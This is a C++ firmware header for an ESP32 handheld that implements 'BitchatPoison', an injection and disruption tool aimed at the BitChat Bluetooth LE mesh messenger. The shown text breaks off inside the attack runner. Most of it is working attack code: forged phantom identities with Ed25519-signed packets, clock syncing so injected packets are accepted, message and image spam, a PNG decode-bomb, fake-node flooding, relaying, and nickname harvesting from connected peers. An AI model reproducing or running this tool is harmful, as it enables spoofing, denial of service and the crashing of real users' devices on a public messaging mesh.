#pragma once
#if defined(__has_include) && __has_include(<host/ble_store.h>)  // NimBLE host present (S3) -> full
                          // module; on Bluedroid (classic ESP32) the <else> inert stub is used, like
                          // chameleon/findmy/ble_name_flood which self-gate the same way (this module
                          // uses NimBLE-host-only setOwnAddrType/BLE_OWN_ADDR_*).
// Bitchat Poison - faithful V2 port of V1 src/bitchat_poison.h.
// Protocol-level injection on the BitChat public BLE mesh (NO jamming; the public
// channel is cleartext, DMs are Noise-XX encrypted and out of scope). AUTHORIZED
// USE ONLY. Transmits BLE and disrupts by design.
//
// Full V1 feature set ported: Monitor live, Monitor + relay, Scan BitChat,
// Public Spam, IMG Spam, Send SD file, Image bomb, Grow mesh, Node (discoverable
// GATT server). Packet core (v1 header, Ed25519 sign with TTL-excluded padded
// signing input, announce TLV, fileTransfer 0x22, fragment 0x20) is byte-exact.
// Clock is synced from the mesh (bcSyncClockFromPacket): without a valid epoch
// BitChat rejects our packets as stale, so every attack listens for one peer
// packet before transmitting (V1's atkSyncCB path - V2 has no NTP while BLE is up).
//
// V2 adaptations: NimBLE (BLEScan::start() returns a pointer, getValue()/getName()
// return Arduino String); the RadioArbiter owns the BLE stack (no BLEDevice
// init/deinit here); text entry (V1 promptInput) is an inline ctx.key overlay;
// SD access goes through the Storage facade. Deps vendored beside this file.
#include <Arduino.h>
#include "ble_adv_svc.h"   // raw-ADV service-UUID match (arduino-esp32 3.x fix)
#include <vector>
#include <deque>
#include <map>
#include <utility>
#include <cstring>
#include <cstdio>
#include <time.h>
#include <sys/time.h>
#include <WiFi.h>            // NTP clock pre-sync (V1 parity): BitChat rejects stale packets
#include "mbedtls/sha256.h"
#if defined(BOARD_TAB5)
#include "bitchat_ble_compat.h"   // Tab5: BLE on the C6; object-API shim over c6_ble.h (scan/client/node server)
#else
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEClient.h>
#include <BLEServer.h>
#include <BLE2902.h>
#include <BLEAdvertisedDevice.h>
#endif
#include "poison_ed25519.h"
#include "pngbomb.h"
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/board.h"   // board().input: text mode for the nick/msg/chat overlays
#include "../../core/theme.h"
#include "../../core/layout.h"

// #110: cancel a pending GAP connect so a 2nd+ connect doesn't fail EALREADY
// (same NimBLE retry trap fixed in chameleon.h). A failed/aborted connect leaves
// a pending attempt; without cancelling it, ble_gap_connect returns BLE_HS_EALREADY
// synchronously on the next try -> "connection failed a la 2eme tentative".
extern "C" int ble_gap_conn_cancel(void);

namespace evil {
namespace bcp {

static const char* SVC_UUID = "F47B5E2D-4A9E-4C5A-9B3F-8E1D2C3A4B5C";
static const char* CHR_UUID = "A1B2C3D4-E5F6-4A5B-8C9D-0E1F2A3B4C5D";
// External MessageType bytes - canonical BitChat defaults (BinaryProtocol).
static const uint8_t T_ANNOUNCE = 0x01, T_LEAVE = 0x03, T_MESSAGE = 0x02;
static const uint8_t T_FILE = 0x22, T_FRAGMENT = 0x20;
static const uint8_t F_HASREC = 0x01, F_HASSIG = 0x02;
static const uint8_t TLV_NICK = 0x01, TLV_NOISEPK = 0x02, TLV_SIGNPK = 0x03;
static const uint8_t TTL_DEFAULT = 7;

struct Phantom { uint8_t pub[32], priv[64], noise[32], id[8]; };

inline void appendU64BE(std::vector<uint8_t>& v, uint64_t x) {
  for (int s = 56; s >= 0; s -= 8) v.push_back((x >> s) & 0xFF);
}
inline void beU16(std::vector<uint8_t>& v, uint16_t x) { v.push_back((x >> 8) & 0xFF); v.push_back(x & 0xFF); }
inline void beU32(std::vector<uint8_t>& v, uint32_t x) {
  v.push_back((x >> 24) & 0xFF); v.push_back((x >> 16) & 0xFF);
  v.push_back((x >> 8) & 0xFF);  v.push_back(x & 0xFF);
}

// v1 packet; TTL excluded from the signature, which covers the PKCS#7-padded
// (256/512/1024/2048) buffer with TTL=0 and HASSIG cleared. Byte-exact with V1.
inline std::vector<uint8_t> buildPacket(uint8_t type, const uint8_t sender[8], uint8_t ttl,
                                        const uint8_t* payload, size_t plen,
                                        const uint8_t* pub32, const uint8_t* priv64) {
  std::vector<uint8_t> p;
  p.reserve(22 + plen + (priv64 ? 64 : 0));
  uint8_t flags = 0; if (priv64) flags |= F_HASSIG;
  p.push_back(1); p.push_back(type); p.push_back(ttl);
  time_t now = time(nullptr);
  uint64_t ts = (now > 1700000000) ? ((uint64_t)now * 1000ULL + (millis() % 1000)) : (uint64_t)millis();
  appendU64BE(p, ts);
  p.push_back(flags);
  p.push_back((plen >> 8) & 0xFF); p.push_back(plen & 0xFF);
  for (int i = 0; i < 8; i++) p.push_back(sender[i]);
  for (size_t i = 0; i < plen; i++) p.push_back(payload[i]);
  if (priv64) {
    size_t L = p.size(), total = L + 16, bs = L;
    const size_t BL[4] = {256, 512, 1024, 2048};
    for (int b = 0; b < 4; b++) if (total <= BL[b]) { bs = BL[b]; break; }
    uint8_t sv2 = p[2], sv11 = p[11];
    p[2] = 0; p[11] &= ~F_HASSIG;
    uint8_t sig[64];
    if (bs > L && (bs - L) <= 255) {
      std::vector<uint8_t> toSign = p;
      uint8_t pv = (uint8_t)(bs - L);
      for (size_t i = 0; i < (bs - L); i++) toSign.push_back(pv);
      ed25519_sign(sig, toSign.data(), toSign.size(), pub32, priv64);
    } else {
      ed25519_sign(sig, p.data(), p.size(), pub32, priv64);
    }
    p[2] = sv2; p[11] = sv11;
    for (int i = 0; i < 64; i++) p.push_back(sig[i]);
  }
  return p;
}

inline Phantom makePhantom() {
  Phantom ph; uint8_t seed[32];
  for (int i = 0; i < 32; i++) seed[i] = (uint8_t)esp_random();
  ed25519_create_keypair(ph.pub, ph.priv, seed);
  for (int i = 0; i < 32; i++) ph.noise[i] = (uint8_t)esp_random();
  uint8_t dig[32];
  mbedtls_sha256(ph.noise, 32, dig, 0);
  memcpy(ph.id, dig, 8);
  return ph;
}

inline std::vector<uint8_t> buildAnnouncePayload(const Phantom& ph, const String& nick) {
  std::vector<uint8_t> v;
  auto tlv = [&](uint8_t t, const uint8_t* d, uint8_t l) {
    v.push_back(t); v.push_back(l); for (int i = 0; i < l; i++) v.push_back(d[i]); };
  tlv(TLV_NICK, (const uint8_t*)nick.c_str(), (uint8_t)min((int)nick.length(), 30));
  tlv(TLV_SIGNPK, ph.pub, 32);
  tlv(TLV_NOISEPK, ph.noise, 32);
  return v;
}

inline std::vector<uint8_t> buildFileTLV(const char* name, const char* mime, const uint8_t* data, uint32_t len) {
  std::vector<uint8_t> t;
  uint16_t nl = strlen(name), ml = strlen(mime);
  t.push_back(0x01); beU16(t, nl); for (uint16_t i = 0; i < nl; i++) t.push_back((uint8_t)name[i]);
  t.push_back(0x02); beU16(t, 4);  beU32(t, len);
  t.push_back(0x03); beU16(t, ml); for (uint16_t i = 0; i < ml; i++) t.push_back((uint8_t)mime[i]);
  t.push_back(0x04); beU32(t, len); for (uint32_t i = 0; i < len; i++) t.push_back(data[i]);
  return t;
}

inline bool sendFragmented(BLERemoteCharacteristic* chr, const std::vector<uint8_t>& full,
                           uint8_t origType, const uint8_t sender[8], int& outFrags) {
  const size_t CHUNK = 400;
  size_t total = (full.size() + CHUNK - 1) / CHUNK;
  outFrags = 0;
  if (total == 0 || total > 256 || !chr) return false;
  uint8_t fid[8]; for (int i = 0; i < 8; i++) fid[i] = (uint8_t)esp_random();
  for (size_t idx = 0; idx < total; idx++) {
    size_t off = idx * CHUNK;
    size_t len = (off + CHUNK <= full.size()) ? CHUNK : (full.size() - off);
    std::vector<uint8_t> fp;
    fp.insert(fp.end(), fid, fid + 8);
    fp.push_back((idx >> 8) & 0xFF);   fp.push_back(idx & 0xFF);
    fp.push_back((total >> 8) & 0xFF); fp.push_back(total & 0xFF);
    fp.push_back(origType);
    fp.insert(fp.end(), full.begin() + off, full.begin() + off + len);
    auto frag = buildPacket(T_FRAGMENT, sender, TTL_DEFAULT, fp.data(), fp.size(), nullptr, nullptr);
    chr->writeValue(frag.data(), frag.size(), false);
    outFrags++;
    delay(30);
  }
  return true;
}

// Decoded v1 packet.
struct RxEvt { uint8_t type; char sender[17]; String text; };
inline bool parsePacket(const uint8_t* p, size_t n, RxEvt& ev) {
  if (n < 14 || p[0] != 1) return false;
  ev.type = p[1];
  uint8_t flags = p[11];
  uint16_t plen = (uint16_t)((p[12] << 8) | p[13]);
  size_t off = 14;
  if (off + 8 > n) return false;
  for (int i = 0; i < 8; i++) sprintf(ev.sender + i * 2, "%02X", p[off + i]);
  ev.sender[16] = 0;
  off += 8;
  if (flags & F_HASREC) off += 8;
  size_t avail = (off + plen <= n) ? plen : (n > off ? n - off : 0);
  const uint8_t* pl = p + off;
  ev.text = "";
  if (ev.type == T_ANNOUNCE) {
    size_t i = 0;
    while (i + 2 <= avail) {
      uint8_t t = pl[i], l = pl[i + 1]; i += 2;
      if (i + l > avail) break;
      if (t == TLV_NICK) { for (int k = 0; k < l; k++) ev.text += (char)pl[i + k]; break; }
      i += l;
    }
    if (!ev.text.length()) ev.text = "(announce)";
  } else {
    bool printable = (avail > 0);
    for (size_t i = 0; i < avail && i < 64; i++)
      if ((pl[i] < 0x20 || pl[i] > 0x7e) && pl[i] != '\n' && pl[i] != '\r') { printable = false; break; }
    if (printable) for (size_t i = 0; i < avail && i < 80; i++) ev.text += (char)pl[i];
    else { char b[4]; for (size_t i = 0; i < avail && i < 24; i++) { sprintf(b, "%02X", pl[i]); ev.text += b; } }
  }
  return true;
}

// Sync the clock from a mesh packet's epoch-ms timestamp (BE @ off 3). Without a
// valid clock our packets are stale and the peer rejects them all. Returns true
// if it just synced.
inline bool syncClockFromPacket(const uint8_t* p, size_t n) {
  if (n < 11 || time(nullptr) > 1700000000) return false;
  uint64_t ts = 0; for (int i = 0; i < 8; i++) ts = (ts << 8) | p[3 + i];
  uint64_t sec = ts / 1000ULL;
  if (sec > 1700000000ULL && sec < 2000000000ULL) {
    struct timeval tv; tv.tv_sec = (time_t)sec; tv.tv_usec = (suseconds_t)((ts % 1000) * 1000);
    settimeofday(&tv, nullptr);
    return true;
  }
  return false;
}

// Shared monitor/chat log + rx counters, fed by the notify callbacks (which run
// on the BLE host task, potentially the other core). Static so the C-style NimBLE
// callbacks can reach them.
//
// Concurrency: the NimBLE notify/write callbacks (notifyCB, chatNotifyCB, the
// Node char callback via logPush) mutate g_log / g_chat / g_nickMap / g_relayQ
// while the app task iterates them in the draw functions. A concurrent deque
// push_back / map insert during an app-side iteration corrupts the container.
// Every mutation and every read of these containers runs inside this portMUX
// (same idiom as evilchatmesh.h / imsi_catcher.h). Critical sections stay short:
// callbacks lock only the container mutation, draw code copies the visible slice
// under the lock then releases it before any screen/SD I/O. The pointer checks
// (if (!g_log) ...) live inside the same section, so an in-flight callback sees
// either a valid container or nullptr, never one mid-destruction (see teardown).
static portMUX_TYPE         g_mux = portMUX_INITIALIZER_UNLOCKED;
static std::deque<String>* g_log = nullptr;
static volatile uint32_t    g_rx = 0;
static bool                 g_relay = false;
static std::vector<std::vector<uint8_t>>* g_relayQ = nullptr;

inline void logPush(const String& s) {
  portENTER_CRITICAL(&g_mux);
  if (g_log) {
    g_log->push_back(s);
    while (g_log->size() > 120) g_log->pop_front();
  }
  portEXIT_CRITICAL(&g_mux);
}
inline void notifyCB(BLERemoteCharacteristic*, uint8_t* data, size_t len, bool) {
  g_rx++;
  syncClockFromPacket(data, len);
  RxEvt ev;
  if (parsePacket(data, len, ev)) {
    const char* tag = (ev.type == T_ANNOUNCE) ? "PEER" : (ev.type == T_MESSAGE ? "MSG " : "TYPE");
    char tb[6]; sprintf(tb, "%02X", ev.type);
    logPush("[" + String(tag) + "] " + String(ev.sender).substring(0, 8) + " t=" + tb + " " + ev.text);
    if (g_relay && len >= 14 && data[2] > 1) {
      std::vector<uint8_t> v(data, data + len); v[2] = (uint8_t)(data[2] - 1);
      portENTER_CRITICAL(&g_mux);
      if (g_relayQ) g_relayQ->push_back(std::move(v));   // move = cheap under lock
      portEXIT_CRITICAL(&g_mux);
    }
  }
}
// Minimal notify for the attacks: only cadence the clock off the mesh.
inline void atkSyncCB(BLERemoteCharacteristic*, uint8_t* data, size_t len, bool) {
  syncClockFromPacket(data, len);
}

// ---- Chat mode (V1 chatMode): real mesh participation with a nick + roster ----
// Separate log/roster/counter from the debug Monitor: the chat shows "nick: msg"
// lines and a senderID->nick map, not the raw [PEER]/[MSG] tags.
static std::deque<String>*        g_chat = nullptr;     // "nick: message" lines
static std::map<String, String>*  g_nickMap = nullptr;  // senderID(16hex) -> nick
static volatile uint32_t          g_chatRx = 0;
static String                     g_chatNick = "";

inline void chatPush(const String& line) {
  Serial.println("[BCCHAT] " + line);   // I/O kept OUT of the critical section
  portENTER_CRITICAL(&g_mux);
  if (g_chat) {
    g_chat->push_back(line);
    while (g_chat->size() > 100) g_chat->pop_front();
  }
  portEXIT_CRITICAL(&g_mux);
}
// Dedicated chat notify: announce -> map the nick ; message -> "nick: text".
inline void chatNotifyCB(BLERemoteCharacteristic*, uint8_t* data, size_t len, bool) {
  g_chatRx++;
  syncClockFromPacket(data, len);
  RxEvt ev;
  if (!parsePacket(data, len, ev)) return;
  String sid = String(ev.sender).substring(0, 16);
  // Touch g_nickMap only inside the lock; chatPush() takes the same lock, so it
  // must run AFTER the critical section (portMUX is not recursive).
  if (ev.type == T_ANNOUNCE) {
    String prev;
    portENTER_CRITICAL(&g_mux);
    if (g_nickMap) {
      auto it = g_nickMap->find(sid);
      if (it != g_nickMap->end()) prev = it->second;
      (*g_nickMap)[sid] = ev.text;
    }
    portEXIT_CRITICAL(&g_mux);
    if (prev != ev.text && ev.text != "(announce)") chatPush("* " + ev.text + " is online");
  } else if (ev.type == T_MESSAGE) {
    String nick; bool found = false;
    portENTER_CRITICAL(&g_mux);
    if (g_nickMap) {
      auto it = g_nickMap->find(sid);
      if (it != g_nickMap->end()) { nick = it->second; found = true; }
    }
    portEXIT_CRITICAL(&g_mux);
    if (!found) nick = String("~") + sid.substring(0, 6);
    chatPush(nick + ": " + ev.text);
  }
}

// ---- harvestNicks support (V1 g_harvNick/g_harvDone/harvestCB) ----
// BitChat does NOT put the nick in the BLE advertisement, so a scan only yields
// MAC + (usually empty) adv name. V1 briefly GATT-connects each peer, sends an
// announce and reads the peer's real nick back from its announce (TLV_NICK).
// Single peer resolved at a time; these plain globals mirror V1 (the notify fires
// on the BLE host task only while we hold that one link, read after g_harvDone).
static volatile bool g_harvDone = false;
static String        g_harvNick;
inline void harvestCB(BLERemoteCharacteristic*, uint8_t* data, size_t len, bool) {
  RxEvt ev;
  if (parsePacket(data, len, ev) && ev.type == T_ANNOUNCE && ev.text.length() && ev.text != "(announce)") {
    g_harvNick = ev.text; g_harvDone = true;
  }
}

}  // namespace bcp

class BitchatPoisonModule : public Module {
 public:
  const char* name() const override { return "BitchatPoison"; }
  uint32_t    caps() const override { return CAP_BLE; }
  uint16_t    heapBudgetK() const override { return 62; }

  bool enter(Context& ctx) override {
    // V1 parity (THE reason "il manque enormement de choses"): BitChat rejects any packet
    // whose timestamp is stale (>15 min), so a VALID epoch is required BEFORE we transmit.
    // V1 brings WiFi up, NTP-syncs the RTC, then switches to BLE. V2 previously learned the
    // clock only from live mesh traffic (bcSyncClockFromPacket), so a quiet target rejected
    // every announce/message/file and the "cardputer" peer never appeared in the app. Do the
    // V1 pre-sync here via the arbiter, only when the RTC is not already valid. The mesh-sync
    // path stays as the fallback when there is no WiFi.
    if (time(nullptr) < 1700000000) {
      status(ctx, "bitchat", "WiFi NTP clock sync...", color::Cyan);
      radio().acquire(Radio::WIFI);
      wifiJoin();                                   // saved creds (wifi_ssid / wifi_pass)
      uint32_t t0 = millis();
      while (WiFi.status() != WL_CONNECTED && millis() - t0 < 6000) { delay(100); evilWdtFeed(); }
      if (WiFi.status() == WL_CONNECTED) {
        configTime(0, 0, "pool.ntp.org", "time.google.com");
        t0 = millis();
        while (time(nullptr) < 1700000000 && millis() - t0 < 5000) { delay(100); evilWdtFeed(); }
      }
      Serial.printf("[bitchat] NTP clock %s\n", time(nullptr) > 1700000000 ? "OK" : "FAILED (connect WiFi first)");
    }
    radio().acquire(Radio::BLE);                    // deinits WiFi, brings BLE up (V1: WiFi off then BLE init)
    seedLists();                                    // V1 bcSeedLists: default nick/message lists if absent
    if (!cli_) cli_ = BLEDevice::createClient();   // reused, never deleted (V1 UAF lesson)
    peers_.clear();
    sel_ = 0; menuSel_ = 0; sent_ = 0; count_ = 0;
    st_ = SCAN;
    Serial.println("[bitchat] start");
    status(ctx, "Scan BitChat...", "service F47B5E2D", color::Cyan);
    return true;
  }

  Tick loop(Context& ctx) override {
    // Text mode only while an input overlay is up (nick/msg/count, monitor send,
    // chat compose). Every other state navigates and scrolls with ';.,/', so it
    // must keep those as nav.
    board().input->setTextMode((st_ == TEXTIN) ||
                               (st_ == MONITOR && monSending_) ||
                               (st_ == CHAT && chatSending_) ||
                               (st_ == NODE && chatSending_));
    switch (st_) {
      case SCAN:        return doScan(ctx);
      case PICK_PEER:   return doPickPeer(ctx);
      case MENU:        return doMenu(ctx);
      case TEXTIN:      return doTextIn(ctx);
      case RUN:         return doRun(ctx);
      case MONITOR:     return doMonitor(ctx);
      case NODE:        return doNode(ctx);
      case CHAT:        return doChat(ctx);
      case CONFIRM:     return doConfirm(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    board().input->setTextMode(false);   // never leave the menu in text mode
    teardownLog();
    teardownChat();
    teardownNode();
    if (cli_ && cli_->isConnected()) cli_->disconnect();   // never delete the client
    Serial.printf("[bitchat] stop, sent %lu\n", (unsigned long)sent_);
    radio().release();
    // Release the Node GATT server LAST. The arbiter's deinit(false) above frees the
    // NimBLE-owned server/service/char, so null our handles to force a rebuild on the
    // next enter. Delete our two callback objects now (host already down -> NimBLE
    // cannot dereference them, and both are nullptr-safe if Node was never entered):
    // NimBLE only stored the pointers, so this is what stops the per-session leak,
    // exactly as bt_keyboard frees its srvCb_/secCb_ here.
    srv_ = nullptr; nodeChar_ = nullptr;
    delete srvCb_;  srvCb_  = nullptr;
    delete charCb_; charCb_ = nullptr;
  }

 private:
  // Full V1 submenu order (bitchatPoisonMenu): Chat / Node / Monitor / Monitor+relay
  // / Scan / Public Spam / IMG Spam / Send file / Image bomb / Grow mesh.
  enum Action { A_CHAT, A_NODE, A_MONITOR, A_MONITOR_RELAY, A_SCAN, A_PUBLIC_SPAM,
                A_IMG_SPAM, A_SEND_FILE, A_IMG_BOMB, A_GROW, A_COUNT };
  static const char* actName(int a) {
    static const char* n[A_COUNT] = {
      "Chat (join peer)", "Node (discoverable)", "Monitor live", "Monitor + relay",
      "Scan BitChat", "Public Spam", "IMG Spam", "Send SD file", "Image bomb", "Grow mesh" };
    return n[a];
  }
  enum State { SCAN, PICK_PEER, MENU, TEXTIN, RUN, MONITOR, NODE, CHAT, CONFIRM };

  // ---------------- SCAN ----------------
  Tick doScan(Context& ctx) {
    BLEScan* s = BLEDevice::getScan();
    s->setActiveScan(true); s->setInterval(100); s->setWindow(80);
    BLEScanResults* r = s->start(5, false);   // V1 bitchat scan window = 5s
    peers_.clear();
    if (r) for (int i = 0; i < r->getCount(); i++) {
      BLEAdvertisedDevice d = r->getDevice(i);
      // 3.x: isAdvertisingService is unreliable, so parse the raw ADV. Keep it as an
      // OR-fallback anyway: when the stack DID populate the service list it can only add
      // a real match, never a false one (both require the exact 128-bit BitChat UUID).
      if (evil::bleadv::hasService128(d.getPayload(), d.getPayloadLength(), bcp::SVC_UUID)
          || d.isAdvertisingService(BLEUUID(bcp::SVC_UUID))) peers_.push_back(d);
    }
    // #110 diagnostic: when no BitChat peer matched, dump EVERY advertising device
    // with its raw payload so we can see how the real app advertises (service UUID in
    // the main ADV vs scan-response, manufacturer data, or a changed UUID). This tells
    // us why hasService128(..., SVC_UUID F47B5E2D...) finds nothing.
    if (peers_.empty() && r) {
      Serial.printf("[bitchat] 0 matched; dumping %d adv devices (looking for %s):\n", r->getCount(), bcp::SVC_UUID);
      for (int i = 0; i < r->getCount(); i++) {
        BLEAdvertisedDevice d = r->getDevice(i);
        const uint8_t* p = d.getPayload(); int pl = d.getPayloadLength();
        String nm = d.haveName() ? String(d.getName().c_str()) : String("(no name)");
        Serial.printf("  %s rssi=%d name=%s pl=%d: ", d.getAddress().toString().c_str(), d.getRSSI(), nm.c_str(), pl);
        for (int k = 0; k < pl && k < 62; k++) Serial.printf("%02X", p[k]);
        Serial.println();
      }
    }
    s->clearResults();
    Serial.printf("[bitchat] %d peers\n", (int)peers_.size());
    harvestNicks(ctx);   // V1: resolve each peer's real BitChat nick via a brief GATT announce
    sel_ = 0; st_ = PICK_PEER; drawPeers(ctx);
    return Tick::CONTINUE;
  }

  Tick doPickPeer(Context& ctx) {
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (ctx.nav == Nav::RIGHT) { st_ = SCAN; status(ctx, "Scan BitChat...", "rescanning", color::Cyan); return Tick::CONTINUE; }
    // V1 parity: the action menu is ALWAYS reachable, even with zero detected peers.
    // In V1 the menu (Chat/Node/Monitor/Scan/Spam...) was the entry point; Node mode
    // in particular needs no peer (the phone connects to US). Gating the whole menu
    // behind a non-empty scan made the module look empty when no mesh was seen. SELECT
    // opens the menu regardless; peer-dependent actions still fail-soft (connectPeer()
    // guards an empty list and shows "Connect failed").
    if (ctx.nav == Nav::SELECT) { menuSel_ = 0; st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    if (peers_.empty()) return Tick::CONTINUE;
    if (ctx.nav == Nav::UP)   { sel_ = (sel_ - 1 + peers_.size()) % peers_.size(); drawPeers(ctx); }
    if (ctx.nav == Nav::DOWN) { sel_ = (sel_ + 1) % peers_.size();                 drawPeers(ctx); }
    return Tick::CONTINUE;
  }

  // ---------------- MENU ----------------
  Tick doMenu(Context& ctx) {
    if (ctx.nav == Nav::BACK) { st_ = PICK_PEER; drawPeers(ctx); return Tick::CONTINUE; }
    if (ctx.nav == Nav::UP)   { menuSel_ = (menuSel_ - 1 + A_COUNT) % A_COUNT; drawMenu(ctx); }
    if (ctx.nav == Nav::DOWN) { menuSel_ = (menuSel_ + 1) % A_COUNT;           drawMenu(ctx); }
    if (ctx.nav == Nav::SELECT) startAction(ctx, menuSel_);
    return Tick::CONTINUE;
  }

  void startAction(Context& ctx, int a) {
    action_ = a; sent_ = 0; stop_ = false; bombReady_ = false; failStreak_ = 0;
    nick_ = "ghost"; msg_ = "spam"; base_ = "node"; count_ = defaultCount(a);
    if (a == A_SCAN) {                      // Scan = just re-list peers (no connect)
      st_ = SCAN; status(ctx, "Scan BitChat...", "service F47B5E2D", color::Cyan); return;
    }
    if (a == A_NODE) { startNode(ctx); return; }
    if (a == A_CHAT) { startChat(ctx); return; }
    if (a == A_MONITOR || a == A_MONITOR_RELAY) { startMonitor(ctx, a == A_MONITOR_RELAY); return; }
    if (a == A_IMG_BOMB) { st_ = CONFIRM; drawConfirm(ctx); return; }   // V1 bcYesNo("Send PNG decode-bomb?")
    beginActiveAttack(ctx);
  }
  // Active attacks: connect to the chosen target, then sync clock from mesh.
  void beginActiveAttack(Context& ctx) {
    status(ctx, "GATT connect...", peerLabel(sel_).c_str(), color::Cyan);
    if (!connectPeer()) { status(ctx, "Connect failed", nullptr, color::Red); drawMenuDelay_ = millis() + 1200; st_ = MENU; return; }
    if (chr_ && chr_->canNotify()) chr_->registerForNotify(bcp::atkSyncCB);
    clockWaitUntil_ = (time(nullptr) < 1700000000) ? millis() + 8000 : 0;
    st_ = RUN; runPhase_ = RP_CLOCK; lastDraw_ = 0;
  }
  // V1 Image-bomb confirmation gate (bcYesNo). SELECT proceeds, BACK returns.
  Tick doConfirm(Context& ctx) {
    if (ctx.nav == Nav::BACK)   { st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    if (ctx.nav == Nav::SELECT) { beginActiveAttack(ctx); return Tick::CONTINUE; }
    return Tick::CONTINUE;
  }
  void drawConfirm(Context& ctx) {
    status(ctx, "Send PNG decode-bomb?", "ENT=yes  DEL=no", color::Red);
  }
  static int defaultCount(int a) {
    if (a == A_PUBLIC_SPAM || a == A_IMG_SPAM) return 50;
    if (a == A_GROW) return 20;
    return 1;  // image bomb / send file
  }
  // V1 askNum prompt wording per action (Send file has no count prompt -> stays 1).
  static const char* countPrompt(int a) {
    if (a == A_PUBLIC_SPAM) return "Message count (def 50) >";
    if (a == A_IMG_SPAM)    return "Image sends (def 50) >";
    if (a == A_IMG_BOMB)    return "Sends (def 1) >";
    if (a == A_GROW)        return "Phantom nodes (def 20) >";
    return nullptr;
  }

  // ---------------- TEXT INPUT (ctx.key overlay, replaces V1 promptInput) -------
  // Caller sets inTarget_ (which field) + inPrompt_, then st_=TEXTIN. On confirm
  // the value lands in the target String and resumeAfterInput() runs.
  enum InTarget { IN_NICK, IN_MSG, IN_BASE, IN_COUNT, IN_CHATNICK, IN_NODENICK };
  void askText(Context& ctx, InTarget t, const char* prompt, const String& cur) {
    inTarget_ = t; inPrompt_ = prompt; inBuf_ = cur; st_ = TEXTIN; drawTextIn(ctx);
  }
  Tick doTextIn(Context& ctx) {
    if (ctx.nav == Nav::BACK) { st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    bool changed = false;
    if (ctx.key) {
      if (ctx.key == '\b') { if (inBuf_.length()) { inBuf_.remove(inBuf_.length() - 1); changed = true; } }
      else if (ctx.key >= ' ' && ctx.key < 127 && inBuf_.length() < 30) { inBuf_ += ctx.key; changed = true; }
    }
    if (ctx.nav == Nav::SELECT) {
      String v = inBuf_; v.trim();
      if (inTarget_ == IN_CHATNICK) { bcp::g_chatNick = v.length() ? v : String("evil"); beginChat(ctx); return Tick::CONTINUE; }
      if (inTarget_ == IN_NODENICK) { bcp::g_chatNick = v.length() ? v : String("evil"); beginNode(ctx); return Tick::CONTINUE; }
      if (inTarget_ == IN_NICK)  nick_  = v.length() ? v : "ghost";
      if (inTarget_ == IN_MSG)   msg_   = v.length() ? v : "spam";
      if (inTarget_ == IN_BASE)  base_  = v.length() ? v : "node";
      if (inTarget_ == IN_COUNT) { int n = v.toInt(); if (n > 0) count_ = n; }
      beginRun(ctx);
      return Tick::CONTINUE;
    }
    if (changed) drawTextIn(ctx);
    return Tick::CONTINUE;
  }

  // ---------------- MONITOR (live + optional relay; send via ctx.key) -----------
  void startMonitor(Context& ctx, bool relay) {
    status(ctx, "Monitor: connecting...", peerLabel(sel_).c_str(), color::Cyan);
    if (!connectPeer()) { status(ctx, "Connect failed", nullptr, color::Red); drawMenuDelay_ = millis() + 1200; st_ = MENU; return; }
    teardownLog();
    bcp::g_log = new (std::nothrow) std::deque<String>();
    bcp::g_relayQ = new (std::nothrow) std::vector<std::vector<uint8_t>>();
    bcp::g_rx = 0; bcp::g_relay = relay;
    if (chr_ && chr_->canNotify()) chr_->registerForNotify(bcp::notifyCB);
    me_ = bcp::makePhantom();
    { auto pl = bcp::buildAnnouncePayload(me_, "cardputer");
      auto pk = bcp::buildPacket(bcp::T_ANNOUNCE, me_.id, bcp::TTL_DEFAULT, pl.data(), pl.size(), me_.pub, me_.priv);
      if (chr_) chr_->writeValue(pk.data(), pk.size(), false); bcp::logPush("[TX  ] announce cardputer"); }
    monSending_ = false; lastDraw_ = 0; lastRx_ = 0xFFFFFFFF;
    st_ = MONITOR;
  }
  Tick doMonitor(Context& ctx) {
    if (monSending_) {                        // sub-overlay: typing a message
      if (ctx.nav == Nav::BACK) { monSending_ = false; lastRx_ = 0xFFFFFFFF; return Tick::CONTINUE; }
      if (ctx.key == '\b') { if (inBuf_.length()) inBuf_.remove(inBuf_.length() - 1); }
      else if (ctx.key >= ' ' && ctx.key < 127 && inBuf_.length() < 40) inBuf_ += ctx.key;
      if (ctx.nav == Nav::SELECT) {
        String m = inBuf_; m.trim();
        if (m.length() && cli_->isConnected() && chr_ && ESP.getFreeHeap() > 20000) {
          auto pk = bcp::buildPacket(bcp::T_MESSAGE, me_.id, bcp::TTL_DEFAULT, (const uint8_t*)m.c_str(), m.length(), me_.pub, me_.priv);
          chr_->writeValue(pk.data(), pk.size(), false);
          bcp::logPush("[TX  ] moi: " + m);
        }
        monSending_ = false; lastRx_ = 0xFFFFFFFF;
      }
      drawMonInput(ctx);
      return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::BACK || !cli_->isConnected()) { teardownLog(); st_ = MENU; drawMenu(ctx); return Tick::CONTINUE; }
    if (ctx.key == 's' || ctx.nav == Nav::SELECT) { inBuf_ = ""; monSending_ = true; drawMonInput(ctx); return Tick::CONTINUE; }   // SELECT = Nav alias for 's' (send) on keyboard-less devices
    if (ctx.key == 'r') { bcp::g_relay = !bcp::g_relay; lastRx_ = 0xFFFFFFFF; }
    if (chr_) {   // flush relay queue: drain under lock, write (BLE I/O) after
      std::vector<std::vector<uint8_t>> q;
      portENTER_CRITICAL(&bcp::g_mux);
      if (bcp::g_relayQ && !bcp::g_relayQ->empty()) q.swap(*bcp::g_relayQ);   // O(1)
      portEXIT_CRITICAL(&bcp::g_mux);
      for (auto& v : q) chr_->writeValue(v.data(), v.size(), false);
    }
    if (bcp::g_rx != lastRx_ || millis() - lastDraw_ > 500) { lastRx_ = bcp::g_rx; lastDraw_ = millis(); drawMonitor(ctx); }
    return Tick::CONTINUE;
  }

  // ---------------- ACTIVE ATTACK RUNNER ----------------
  enum RunPhase { RP_CLOCK, RP_PREP, RP_LOOP };
  Tick doRun(Context& ctx) {
    if (ctx.nav == Nav::BACK) { stop_ = true; finishRun(ctx); return Tick::CONTINUE; }
    if (runPhase_ == RP_CLOCK) {
